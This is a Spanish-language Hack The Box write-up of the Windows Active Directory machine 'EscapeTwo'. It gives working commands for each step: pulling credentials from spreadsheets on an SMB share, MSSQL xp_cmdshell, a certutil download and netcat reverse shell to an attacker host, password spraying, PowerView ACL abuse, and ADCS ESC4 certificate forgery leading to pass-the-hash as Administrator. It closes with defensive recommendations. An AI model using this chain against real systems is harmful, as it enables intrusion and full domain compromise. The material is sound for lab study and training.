# EscapeTwo — Hack The Box

**Plataforma:** Hack The Box
**Dificultad:** 🟢 Fácil
**SO:** Windows (Active Directory)
**Autor de la máquina:** No confirmado en las capturas
**Fecha de resolución:** 2026
**Técnicas:** Recurso SMB `Accounting Department` con hojas de cálculo filtradas (credenciales) · MSSQL como `sa` · `xp_cmdshell` → reverse shell · Credencial del servicio SQL filtrada en `sql-Configuration.INI` · Password spraying · BloodHound (`WriteOwner` sobre otra cuenta) · PowerView (`Set-DomainObjectOwner` + `ResetPassword`) · **ADCS ESC4** (plantilla de certificado mal configurada) vía `certipy-ad` → Administrator

---

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Acceso inicial](#3-acceso-inicial)
4. [Obtención de shell](#4-obtención-de-shell)
   - [Escalada de privilegios](#escalada-de-privilegios)
5. [Post-explotación y flags](#5-post-explotación-y-flags)
6. [Lección aprendida y recomendaciones defensivas](#6-lección-aprendida-y-recomendaciones-defensivas)
7. [Flujo de ataque](#7-flujo-de-ataque)

---

## 1. Reconocimiento

```bash
ping -c 2 10.129.99.96
```

![](Imagenes/01-ping.png)

TTL 127 → sistema Windows.

Escaneo completo de puertos TCP:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.99.96
```

![](Imagenes/02-nmap-allports.png)

```bash
enum-nmap AllPorts
```

![](Imagenes/03-enum-nmap-herramienta-propia.png)

> 💡 25 puertos abiertos, incluyendo **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/GC), 464 (kpasswd), 1433 (MSSQL), 5985/47001 (WinRM)** — controlador de dominio de Active Directory con una instancia de **Microsoft SQL Server** expuesta.

Escaneo de versión y scripts por defecto:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,47001,49664,49665,49666,49667,49689,49690,49695,49702,49724,49734 -oN Ports 10.129.99.96
```

![](Imagenes/04-nmap-version-servicios-dominio-sequel.png)

```
389/tcp  open  ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
1433/tcp open  ms-sql-s  Microsoft SQL Server 2019 15.00.2000.00; RTM
ssl-cert: Subject: commonName=DC01.sequel.htb
```

> 💡 Dominio **`sequel.htb`**, controlador de dominio **`DC01`**. El propio banner de MSSQL confirma `NetBIOS_Domain_Name: SEQUEL`, `DNS_Computer_Name: DC01.sequel.htb`.

Añadimos el dominio al `/etc/hosts`:

![](Imagenes/05-etc-hosts-sequel.png)

## 2. Enumeración

Entre la documentación del cliente aparece un fichero con contenido extraído de una hoja de cálculo, con una credencial ya visible:

![](Imagenes/06-contenido-xlsx-password-rose.png)

```
rose:KxEPkKe6R8su
```

> 💡 Esta contraseña corresponde a la cuenta `rose`. Más adelante, al descargar y examinar directamente las hojas de cálculo del recurso `Accounting Department`, se confirma el mismo patrón: el contenido de un `.xlsx` (que internamente es un ZIP con XML) revela credenciales en texto plano con solo descomprimirlo y leer `sharedStrings.xml` — sin necesidad de abrir el fichero con Excel.

Con la contraseña de `rose` enumeramos usuarios del dominio vía RPC:

```bash
rpcclient -U "rose" 10.129.99.96
enumdomusers
```

![](Imagenes/07-rpcclient-enumdomusers-rose.png)

```
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[michael] rid:[0x44f]
user:[ryan] rid:[0x45a]
user:[oscar] rid:[0x45c]
user:[sql_svc] rid:[0x462]
user:[rose] rid:[0x641]
user:[ca_svc] rid:[0x647]
```

![](Imagenes/08-fichero-users-diccionario.png)

## 3. Acceso inicial — credenciales filtradas en hojas de cálculo

Confirmamos el acceso SMB con `rose` y enumeramos los recursos compartidos:

```bash
netexec smb 10.129.99.96 -u rose -p 'KxEPkKe6R8su'
netexec smb 10.129.99.96 -u rose -p 'KxEPkKe6R8su' --shares
```

![](Imagenes/09-netexec-smb-login-shares-rose.png)

```
Accounting Department READ
```

> 💡 El recurso **`Accounting Department`** es legible por `rose`, además de los recursos administrativos habituales (`C$`, `ADMIN$`, `NETLOGON`, `SYSVOL`, `Users`, `IPC$`).

```bash
smbclient "//10.129.99.96/Accounting Department" -U 'rose'
get accounts.xlsx
get accounting_2024.xlsx
```

![](Imagenes/10-smbclient-accounting-department-descarga-xlsx.png)

Un `.xlsx` es, en realidad, un ZIP. Lo descomprimimos para leer su contenido en crudo:

```bash
unzip accounts.xlsx
```

![](Imagenes/11-unzip-accounts-xlsx.png)

```bash
cat xl/sharedStrings.xml
```

![](Imagenes/12-cat-sharedstrings-xml-credenciales.png)

Que, formateado, contiene una tabla completa de empleados con usuario y contraseña:

![](Imagenes/13-tabla-credenciales-angela-oscar-kevin-sa.png)

| Nombre | Usuario | Contraseña |
|--------|---------|------------|
| Angela Martin | `angela` | `0fwz7Q4mSpurIt99` |
| Oscar Martinez | `oscar` | `86LxLBMgEWaKUnBG` |
| Kevin Malone | `kevin` | `Md9Wlq1E5bZnVDVo` |
| — (`sa@sequel.htb`) | `sa` | `MSSQLP@ssw0rd!` |

> 💡 Una hoja de cálculo de contabilidad, pensada para uso interno, contiene además la credencial del usuario administrador por defecto de SQL Server (`sa`) — un error de higiene de credenciales que da acceso directo al motor de base de datos.

## 4. Obtención de shell

Con `sa:MSSQLP@ssw0rd!` nos autenticamos directamente en el MSSQL:

```bash
mssqlclient.py sequel.htb/sa@10.129.99.96
```

![](Imagenes/14-mssqlclient-sa-login.png)

`sa` es administrador del servidor SQL, lo que permite habilitar `xp_cmdshell` (ejecución de comandos del sistema operativo desde SQL):

```sql
enable_xp_cmdshell
xp_cmdshell whoami
```

![](Imagenes/15-enable-xp-cmdshell-whoami-sql-svc.png)

```
output: sequel\sql_svc
```

> 💡 `xp_cmdshell` es un procedimiento almacenado extendido de SQL Server que ejecuta comandos arbitrarios del sistema operativo con el contexto del servicio SQL — deshabilitado por defecto, pero cualquier cuenta `sysadmin` (como `sa`) puede reactivarlo.

Preparamos una `nc.exe` para servirla por HTTP:

![](Imagenes/16-ls-binarios-windows-resources-nc-exe.png)
![](Imagenes/17-nc-listener-4444.png)

```sql
xp_cmdshell mkdir C:\Temp
xp_cmdshell dir C:\Temp
```

![](Imagenes/18-xp-cmdshell-mkdir-dir-temp.png)

```sql
xp_cmdshell certutil -urlcache -split -f http://10.10.15.31:8081/nc.exe C:\Temp\nc.exe
```

![](Imagenes/19-xp-cmdshell-certutil-descarga-nc-exe.png)

```sql
xp_cmdshell C:\Temp\nc.exe -e cmd.exe 10.10.15.31 4444
```

![](Imagenes/20-xp-cmdshell-nc-reverse-shell-cmd.png)

Shell confirmada como `sequel\sql_svc`.

## Escalada de privilegios

Explorando el sistema de ficheros encontramos los binarios de instalación de SQL Server:

```
dir C:\
```

![](Imagenes/21-dir-c-sql2019.png)

```
cd C:\SQL2019\ExpressAdv_ENU
dir
```

![](Imagenes/22-dir-sql2019-expressadv-enu.png)

```
type sql-Configuration.INI
```

![](Imagenes/23-type-sql-configuration-ini-password-sql-svc.png)

```
SQLSVCACCOUNT="SEQUEL\sql_svc"
SQLSVCPASSWORD="WqSZAF6CysDQbGb3"
SAPWD="MSSQLP@ssw0rd!"
```

> 💡 El fichero de configuración usado durante la instalación de SQL Server, dejado en disco, contiene en texto plano la contraseña de la cuenta de servicio `sql_svc` **y** la de `sa` — un patrón muy habitual: credenciales de instalación que nunca se eliminan ni se rotan.

Probamos esa contraseña contra todos los usuarios conocidos del dominio:

```bash
netexec smb 10.129.99.96 -u users -p 'WqSZAF6CysDQbGb3' --continue
```

![](Imagenes/24-netexec-spray-password-sql-svc-ryan-valido.png)

```
[+] sequel.htb\ryan:WqSZAF6CysDQbGb3
[+] sequel.htb\sql_svc:WqSZAF6CysDQbGb3
```

> 💡 La misma contraseña de la cuenta de servicio es reutilizada por un usuario real, `ryan` — reutilización de contraseñas entre cuentas de servicio y cuentas humanas.

```bash
netexec winrm 10.129.99.96 -u ryan -p 'WqSZAF6CysDQbGb3'
```

![](Imagenes/25-netexec-winrm-ryan-pwn3d.png)

```
WINRM [+] sequel.htb\ryan:WqSZAF6CysDQbGb3 (Pwn3d!)
```

```bash
evil-winrm -u 'ryan' -p 'WqSZAF6CysDQbGb3' -i 10.129.99.96
```

![](Imagenes/26-evil-winrm-ryan-user-txt.png)

`user.txt` (34 bytes) confirmado en el escritorio de `ryan` — primera flag.

### De `ryan` a Administrator — abuso de ACLs y ADCS (ESC4)

Recolectamos el dominio con BloodHound usando la credencial de `ryan`:

```bash
bloodhound-python -u 'ryan' -p 'WqSZAF6CysDQbGb3' -d sequel.htb -ns 10.129.99.96 -c All --zip
```

![](Imagenes/27-bloodhound-python-recoleccion.png)

Al cargarlo en BloodHound, `ryan` tiene **`WriteOwner`** sobre la cuenta `ca_svc`:

![](Imagenes/28-bloodhound-writeowner-ryan-ca-svc.png)

> 💡 `WriteOwner` permite a `ryan` convertirse en propietario del objeto `ca_svc`, y como propietario, concederse a sí mismo permisos adicionales (como `ResetPassword`) sobre esa cuenta.

Subimos **PowerView** a la sesión WinRM para abusar de ese permiso:

![](Imagenes/29-ls-powerview-ps1-subida.png)
![](Imagenes/30-evil-winrm-upload-powerview.png)

```powershell
Set-DomainObjectOwner -Identity "ca_svc" -OwnerIdentity "ryan"
Add-DomainObjectAcl -TargetIdentity "ca_svc" -Rights ResetPassword -PrincipalIdentity "ryan"
$cred = ConvertTo-SecureString "Password123!!" -AsPlainText -Force
Set-DomainUserPassword -Identity "ca_svc" -AccountPassword $cred
```

![](Imagenes/31-powerview-set-domainobjectowner-acl-resetpassword-ca-svc.png)

```bash
netexec smb 10.129.99.96 -u ca_svc -p 'Password123!!'
```

![](Imagenes/32-netexec-smb-ca-svc-password-valida.png)

Confirmado: la nueva contraseña de `ca_svc` es válida. El nombre de la cuenta (`ca_svc`, "Certificate Authority service") sugiere relación con **ADCS** (Active Directory Certificate Services):

```bash
certipy-ad find -u 'ca_svc@sequel.htb' -p 'Password123!!' -dc-ip 10.129.99.96 -stdout
```

![](Imagenes/33-certipy-find-stdout-ca-sequel-dc01.png)

BloodHound confirma que `ca_svc` pertenece al grupo **`Cert Publishers`**:

![](Imagenes/34-bloodhound-ca-svc-memberof-cert-publishers.png)

```bash
certipy-ad find -u 'ca_svc@sequel.htb' -p 'Password123!!' -dc-ip 10.129.99.96 -stdout -vulnerable
```

![](Imagenes/35-certipy-find-vulnerable-esc4-dundermifflinauthentication.png)

```
Template Name   : DunderMifflinAuthentication
[*] ESC4        : 'CA_SVC' has dangerous permissions
```

> 💡 **ESC4**: `ca_svc` tiene permisos peligrosos (control total) sobre la plantilla de certificado `DunderMifflinAuthentication`. Eso permite reescribir la configuración de la propia plantilla para hacerla vulnerable a suplantación — por ejemplo, habilitando que el solicitante especifique un UPN (`ENROLLEE_SUPPLIES_SUBJECT`) y el uso de autenticación de cliente — y luego solicitar un certificado para cualquier usuario, incluido Administrator.

```bash
certipy-ad template -u 'ca_svc@sequel.htb' -p 'Password123!!' -template 'DunderMifflinAuthentication' -write-default-configuration -dc-ip 10.129.99.96
certipy-ad req -u 'ca_svc@sequel.htb' -p 'Password123!!' -ca 'sequel-DC01-CA' -template 'DunderMifflinAuthentication' -upn 'administrator@sequel.htb' -dc-ip 10.129.99.96
```

![](Imagenes/36-certipy-template-overwrite-req-administrator-pfx.png)

```
Got certificate with UPN 'administrator@sequel.htb'
Saving certificate and private key to 'administrator.pfx'
```

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.99.96
```

![](Imagenes/37-certipy-auth-pfx-nt-hash-administrator.png)

```
Got hash for 'administrator@sequel.htb': aad3b435b51404eeaad3b435b51404ee:7a8d4e04986afa8ed4060f75e5a0b3ff
```

```bash
evil-winrm -u 'administrator' -H '7a8d4e04986afa8ed4060f75e5a0b3ff' -i 10.129.99.96
```

## 5. Post-explotación y flags

![](Imagenes/38-evil-winrm-administrator-root-txt.png)

`root.txt` (34 bytes) confirmado en el escritorio de Administrator — compromiso total del dominio acreditado.

## 6. Lección aprendida y recomendaciones defensivas

| Vulnerabilidad | Dónde | Impacto |
|----------------|-------|---------|
| Credenciales en texto plano dentro de hojas de cálculo en un recurso SMB | Share `Accounting Department` | Filtra usuarios, contraseñas y la credencial de `sa` de SQL Server |
| Fichero de configuración de instalación de SQL Server (`sql-Configuration.INI`) sin eliminar | `C:\SQL2019\ExpressAdv_ENU` | Filtra la contraseña de la cuenta de servicio `sql_svc` |
| Reutilización de contraseña entre una cuenta de servicio y una cuenta humana | `sql_svc` / `ryan` | Permite movimiento lateral directo a un usuario con acceso WinRM |
| Permiso `WriteOwner` mal concedido sobre una cuenta de servicio | `ryan` → `ca_svc` | Permite tomar el control total de `ca_svc` y resetear su contraseña |
| Plantilla de certificado AD CS mal configurada (**ESC4**) | `DunderMifflinAuthentication` | Cualquier titular de control total sobre la plantilla puede reconfigurarla y emitir certificados que suplantan a cualquier usuario, incluido Administrator |

- No almacenar credenciales en texto plano en documentos de Office accesibles por red; recordar que `.xlsx`/`.docx` son ZIPs y su contenido es trivialmente extraíble sin contraseña de apertura.
- Eliminar los ficheros de configuración de instalación (`*.INI`) que contienen contraseñas en texto plano tras completar la instalación de cualquier producto.
- Nunca reutilizar la contraseña de una cuenta de servicio en una cuenta de usuario humana.
- Auditar y restringir estrictamente qué principals tienen `WriteOwner`/`GenericAll`/`GenericWrite` sobre cuentas sensibles, especialmente cuentas de servicio con privilegios elevados (como `ca_svc`, vinculada a ADCS).
- Revisar periódicamente las plantillas de certificado con herramientas como `certipy-ad find -vulnerable` o Certify, y retirar los permisos de control total/escritura sobre plantillas a cualquier principal que no sea estrictamente necesario (ESC1-ESC4).

## 7. Flujo de ataque

```mermaid
flowchart TD
    A["Enumerar recursos SMB\ncon credencial inicial"] --> B{"¿Hay documentos de Office\n(.xlsx/.docx) accesibles?"}
    B -- no --> Z["Buscar otro vector"]
    B -- sí --> C["Descomprimir el documento\ny leer sharedStrings.xml\n(sin necesitar contraseña)"]
    C --> D{"¿Contiene credenciales\nen texto plano?"}
    D -- no --> Z
    D -- sí --> E["Probar credenciales contra\nservicios expuestos (MSSQL, SMB...)"]
    E --> F{"¿Alguna es cuenta\nsysadmin de MSSQL?"}
    F -- sí --> G["Habilitar xp_cmdshell\n→ ejecución de comandos"]
    G --> H["Transferir binario y\nobtener reverse shell"]
    H --> I["Buscar ficheros de\nconfiguración/instalación\ncon credenciales"]
    I --> J{"¿Contraseña de cuenta\nde servicio reutilizada\npor un usuario real?"}
    J -- sí --> K["Acceso remoto (WinRM)\ncomo ese usuario"]
    K --> L["Recolectar el dominio\ncon BloodHound"]
    L --> M{"¿El usuario tiene\nWriteOwner/GenericAll sobre\notra cuenta?"}
    M -- no --> Z
    M -- sí --> N["Tomar propiedad de la cuenta\ny concederse ResetPassword\n(PowerView)"]
    N --> O["Resetear la contraseña\nde la cuenta controlada"]
    O --> P{"¿Esa cuenta tiene\npermisos peligrosos sobre\nuna plantilla ADCS (ESC4)?"}
    P -- no --> Z
    P -- sí --> Q["Reescribir la plantilla para\npermitir suplantar UPN"]
    Q --> R["Solicitar certificado\ncon UPN de Administrator"]
    R --> S["certipy auth → hash NT\nde Administrator"]
    S --> T["Pass-the-hash →\ncompromiso total"]
```

> 💡 **El porqué de cada paso:** esta máquina encadena tres filtraciones de credenciales de naturaleza distinta (documento de oficina, fichero de instalación, reutilización de contraseña) antes de llegar al verdadero vector de escalada: un abuso de permisos de AD sobre una cuenta de servicio vinculada a la PKI del dominio. Cada vez que una cuenta de servicio aparece con un nombre sugerente (`ca_svc` → Certificate Authority), vale la pena comprobar de inmediato con `certipy-ad find -vulnerable` si hay plantillas ADCS mal configuradas antes de buscar otras vías de escalada más laboriosas.

---

*Writeup por [Arabot](https://github.com/Caan31) · Hack The Box · 2026*
*¿Te ha ayudado? Dale una ⭐ al repositorio.*
